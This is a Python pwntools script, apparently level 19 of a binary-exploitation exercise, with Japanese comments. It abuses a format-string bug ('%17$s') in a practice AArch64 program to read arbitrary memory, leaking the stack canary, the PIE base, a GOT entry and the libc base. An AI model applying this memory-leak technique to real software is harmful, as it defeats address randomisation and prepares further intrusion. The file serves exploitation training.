"""%s による任意読み出し（Lv19）。"""

from .common import *

from . import marker as stage_marker

def main() -> bool:
    """%s で任意の場所を読む。

    printf の可変長引数は 9 個目からスタックから取られる。この題材では buf+64 が
    17 番目の引数なので、そこに読みたいアドレスを 8 バイト置けば `%17$s` が
    その場所の文字列（生バイト）を出してくれる。scanf("%s") は空白でしか切れないので、
    アドレスに含まれる NUL はそのまま置ける（0x09〜0x0d と 0x20 だけが禁じ手）。
    """
    elf = ELF(binary("hello_aarch64_fmt"), checksec=False)
    libc = libc_elf()

    candidates = ("printf", "putchar", "puts", "__isoc99_scanf", "__isoc23_scanf", "__libc_start_main", "abort")
    target_sym = next(
        (s for s in candidates if s in elf.got and s in libc.symbols and (libc.symbols[s] & 0xFF) != 0),
        "printf",
    )

    def read_at(io, addr):
        fmt = b"%17$s|"
        # 埋めは NUL にする。scanf は NUL を普通のバイトとして書くので、
        # printf 側は書式文字列の直後で止まり、余計な A やポインタが混ざらない。
        payload = fmt + b"\x00" * (64 - len(fmt)) + p64(addr)
        if not clean(payload):
            return None                      # アドレスに空白バイトが混じった
        io.sendline(payload)
        raw = io.recvuntil(b"|", timeout=3)
        if not raw.endswith(b"|"):
            log.debug(f"read_at({addr:#x}): 区切り '|' 未着（タイムアウト／切断: {raw!r}）")
            return None
        out = raw[:-1]
        if not io.recvline(timeout=1):        # putchar('\n') の分を捨てる
            log.debug(f"read_at({addr:#x}): 改行待機がタイムアウト")
        return out if out else None

    for attempt in range(1, 16):
        io = process(binary("hello_aarch64_fmt"))
        try:
            canary, ret = leak_fmt(io)
            if canary is None:
                continue
            pie = pie_from_ret(elf, ret)

            got_addr = pie + elf.got[target_sym]
            raw = read_at(io, got_addr)
            if raw is None or len(raw) < 5:
                continue
            resolved_addr = int.from_bytes(raw[:8].ljust(8, b"\x00"), "little")
            base_libc = resolved_addr - libc.symbols[target_sym]
            if base_libc & 0xFFF or not base_libc:
                continue

            # リークから出したベースを、プロセスの maps と突き合わせる（README の「検算」）。
            # maps が読めない環境（qemu で見えない等）ではスキップし、読めたときだけ照合する。
            mapped = libc_base(io.pid)
            if mapped is not None and mapped != base_libc:
                log.info(f"attempt {attempt}: maps の libc={mapped:#x} とリーク {base_libc:#x} が食い違う")
                continue

            magic = read_at(io, base_libc)        # libc の先頭は \x7fELF のはず
            if magic is None or not magic.startswith(b"\x7fELF"):
                # 2 回目の読みが噛み合わなかった（前の出力の取りこぼし等）。プロセスごとやり直す
                log.info(f"attempt {attempt}: libc 先頭が読めなかった（{magic[:4] if magic else None!r}）")
                continue
            log.success(f"pie={pie:#x} {target_sym}@got={got_addr:#x} -> {resolved_addr:#x} "
                        f"libc={base_libc:#x} (attempt {attempt})")
            print(f"libc 先頭 4 バイト: {magic[:4]!r}")
            print(stage_marker(19))
            return True
        finally:
            io.close()
    return False


def run() -> bool:
    return bool(main())
